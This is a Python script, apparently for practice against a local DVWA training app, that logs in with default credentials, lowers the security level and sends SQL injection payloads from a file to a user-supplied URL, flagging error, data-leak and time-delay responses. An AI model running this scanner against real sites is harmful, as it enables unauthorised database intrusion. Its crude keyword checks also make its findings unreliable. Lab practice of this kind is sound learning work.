import requests

session = requests.Session()

import re

# Fetch user_token for DVWA login
login_page = session.get("http://localhost/dvwa/login.php")
match = re.search(r"name=['\"]user_token['\"] value=['\"]([a-f0-9]+)['\"]", login_page.text, re.IGNORECASE)

data = {
    "username": "admin",
    "password": "password",
    "Login": "Login"
}
if match:
    data["user_token"] = match.group(1)

# Auto login
session.post("http://localhost/dvwa/login.php", data=data)

# Set security level to low so vulnerabilities work
session.cookies.set("security", "low")

# Load YOUR payload file!
def load_payloads(filename):
    payloads = []
    try:
        with open(filename, "r", errors="ignore") as f:
            for line in f:
                line = line.strip()
                # Skip empty lines and category headers
                if line and not line.startswith("📋") \
                and not line.startswith("MySQL") \
                and not line.startswith("MSSQL") \
                and not line.startswith("PostgreSQL") \
                and not line.startswith("Oracle") \
                and not line.startswith("Common") \
                and not line.startswith("Advanced") \
                and not line.startswith("Here"):
                    payloads.append(line)
    except FileNotFoundError:
        print(f"[!] Error: Payload file '{filename}' not found.")
    return payloads

# SQLi Scanner with YOUR payloads
def sqli_scan(target, payloads):
    print(f"[*] SQLi scanning: {target}")
    print(f"[*] Loaded {len(payloads)} payloads")
    print("-" * 50)
    
    vulnerable = []
    
    for payload in payloads:  # test first 20
        url = target + payload
        try:
            # Send payload
            response = session.get(url, timeout=5)
            
            # 1. Check for SQL errors
            errors = [
                "mysql", "syntax error",
                "sql", "warning",
                "you have an error",
                "unclosed quotation"
            ]
            for error in errors:
                if error in response.text.lower():
                    print(f"[VULNERABLE (Error)] {payload[:50]}")
                    vulnerable.append(payload)
                    break
                    
            # 2. Check for successful Union extraction (e.g. displaying username/version)
            if payload not in vulnerable:
                success_indicators = [
                    "admin", "root", "dvwa", "10.", "ubuntu", "debian"
                ]
                for indicator in success_indicators:
                    if indicator in response.text.lower():
                        print(f"[VULNERABLE (Data Extracted)] {payload[:50]}")
                        vulnerable.append(payload)
                        break
                        
            # 3. Check for Time-Based delays (Blind SQLi)
            if payload not in vulnerable and response.elapsed.total_seconds() > 4:
                print(f"[VULNERABLE (Time Delay)] {payload[:50]}")
                vulnerable.append(payload)
                
        except requests.exceptions.Timeout:
            print(f"[VULNERABLE (Time Delay - Timeout)] {payload[:50]}")
            vulnerable.append(payload)
        except Exception as e:
            pass
    
    print(f"\n[SUMMARY] {len(vulnerable)} payloads worked!")
    return vulnerable

# Run it!
if __name__ == "__main__":
    print("\n--- SQLi Auto Scanner ---")
    target = input("Enter target URL (e.g., http://localhost/dvwa/vulnerabilities/sqli/?id=): ").strip()
    if not target:
        target = "http://localhost/dvwa/vulnerabilities/sqli/?id="
        
    if "?" not in target:
        print("[!] Warning: Target URL does not contain a query parameter (?). Appending '?id=' to test.")
        if not target.endswith("/"):
            target += "/"
        target += "?id="
        
    payload_file = input("Enter payload file (default: sqlpaylods.txt): ").strip()
    if not payload_file:
        payload_file = "sqlpaylods.txt"
        
    payloads = load_payloads(payload_file)
    if payloads:
        sqli_scan(target, payloads)
    else:
        print("[!] No payloads loaded. Exiting.")